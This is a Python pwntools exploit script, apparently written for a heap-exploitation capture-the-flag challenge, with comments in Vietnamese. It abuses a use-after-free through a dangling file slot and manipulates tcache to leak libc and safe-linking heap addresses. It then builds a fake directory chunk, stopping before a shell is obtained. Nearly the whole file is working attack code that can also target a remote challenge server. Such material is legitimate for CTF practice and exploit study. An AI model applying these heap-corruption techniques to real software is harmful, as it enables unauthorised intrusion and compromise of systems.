#!/usr/bin/env python3
from pwn import *
import re

context.log_level = "debug"

context.binary = exe = ELF("./prob", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

HOST, PORT = "chall.blackpinker.com", 5000

def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process(['./ld-linux-x86-64.so.2', './prob'], env={"LD_PRELOAD": "./libc.so.6"})

p = start()

def sla(x, y):
    p.sendlineafter(x, str(y).encode() if isinstance(y, int) else y)

def menu(x):
    sla(b"$ ", x)

def mkdir(slot, name):
    menu(3)
    sla(b"dir slot: ", slot)
    sla(b"name: ", name)

def cd(slot):
    menu(4)
    sla(b"dir slot: ", slot)

def write_file(idx, data, size=None):
    if size is None:
        size = len(data)
    menu(1)
    sla(b"file idx: ", idx)
    sla(b"size: ", size)
    p.send(data)

def read_file(idx):
    menu(2)
    sla(b"file idx: ", idx)
    return p.recvuntil(b"\n1. write", drop=False)

def ls():
    menu(5)
    return p.recvuntil(b"\n1. write", drop=False)

def parse_heap_leak(out):
    m = re.search(br"d  \[1\] (.*?)\n", out, re.S)
    assert m, out
    raw = m.group(1)
    heap_key = u64(raw.ljust(8, b"\x00"))
    heap_page = heap_key << 12
    A = heap_page + 0x340
    log.info(f"heap_key  = {heap_key:#x}")
    log.info(f"heap_page = {heap_page:#x}")
    log.info(f"A chunk   = {A:#x}")
    return A

def parse_libc_leak(out):
    mode = re.search(br"mode    : ([0-7]+)", out).group(1)
    chks = re.search(br"chksum  : ([0-9a-fA-F]+)", out).group(1)
    low = int(mode, 8) & 0xffffffff
    high = int(chks, 16)
    leak = low | (high << 32)
    log.success(f"libc leak = {leak:#x}")
    return leak

def dir_raw(out, idx=1):
    m = re.search(rb"d  \[%d\] (.*?)\n" % idx, out, re.S)
    assert m, out
    return m.group(1)

# ---------- heap/libc setup ----------
mkdir(0, b"root")
cd(0)

# 0..7 dùng để fill tcache + victim
# 8 là guard để chunk 7 không bị merge với top chunk
for i in range(9):
    write_file(i, bytes([0x41 + i]) * 0x78, 0x78)

# fill tcache[0xa0]
for i in range(7):
    read_file(i)

# chunk 7 không vào tcache nữa, đi unsorted/smallbin
read_file(7)

# calloc(0x90) sẽ reuse chunk 7
mkdir(1, b"AAAABBBB")

# free dir1 qua dangling file slot 7
# size = 0 nên không crash
read_file(7)

# QUAN TRỌNG: drain 7 chunk trong tcache[0xa0]
# để malloc continuation chunk sau đó lấy lại chunk dir1
for i in range(7):
    write_file(i, b"T" * 0x78, 0x78)

# Allocate file lớn.
# First chunk lấy từ top, continuation chunk size 0xa0 sẽ reuse dir1.
write_file(1, b"C" * 0x1000 + b"D" * 0x88, 0x1088)

# Lúc này fs[1] trỏ vào continuation chunk.
# qword đầu của nó còn là unsorted-bin fd => libc leak.
out = ls()
raw = dir_raw(out, 1)
libc_leak = u64(raw.ljust(8, b"\x00"))

log.success(f"libc leak = {libc_leak:#x}")

# Với libc bạn lấy từ Docker, offset local mình tính được là:
libc.address = libc_leak - 0x219d70
log.success(f"libc base = {libc.address:#x}")

# Free file lớn, continuation chunk dir1 đi vào tcache.
read_file(1)

# Sau khi free, qword đầu của fs[1] là safe-linking key: chunk_addr >> 12.
out = ls()
raw = dir_raw(out, 1)

if len(raw) < 5:
    log.warning(f"heap leak bị truncate do byte null: {raw.hex()}")
    log.warning("Chạy lại script một lần nữa, do ls dùng %s nên đôi khi heap key bị cắt sớm.")
    exit()

heap_key = u64(raw.ljust(8, b"\x00"))
heap_page = heap_key << 12

# Với layout mới có guard slot 8, continuation/dir1 chunk nằm ở heap_page + 0x7a0
A = heap_page + 0x7a0

log.success(f"heap_page = {heap_page:#x}")
log.success(f"A / fake dir chunk = {A:#x}")

# Test fake dir primitive only
GUARD_FILE = A + 0xa0

contA  = b"X" * 8
contA += p64(GUARD_FILE)
contA += b"Y" * (0x88 - len(contA))

write_file(5, b"I" * 0x1000 + contA, 0x1088)

cd(1)
out = read_file(0)
log.info(out)

# Không p.interactive() ở đây, vì chưa có shell.
# p.interactive()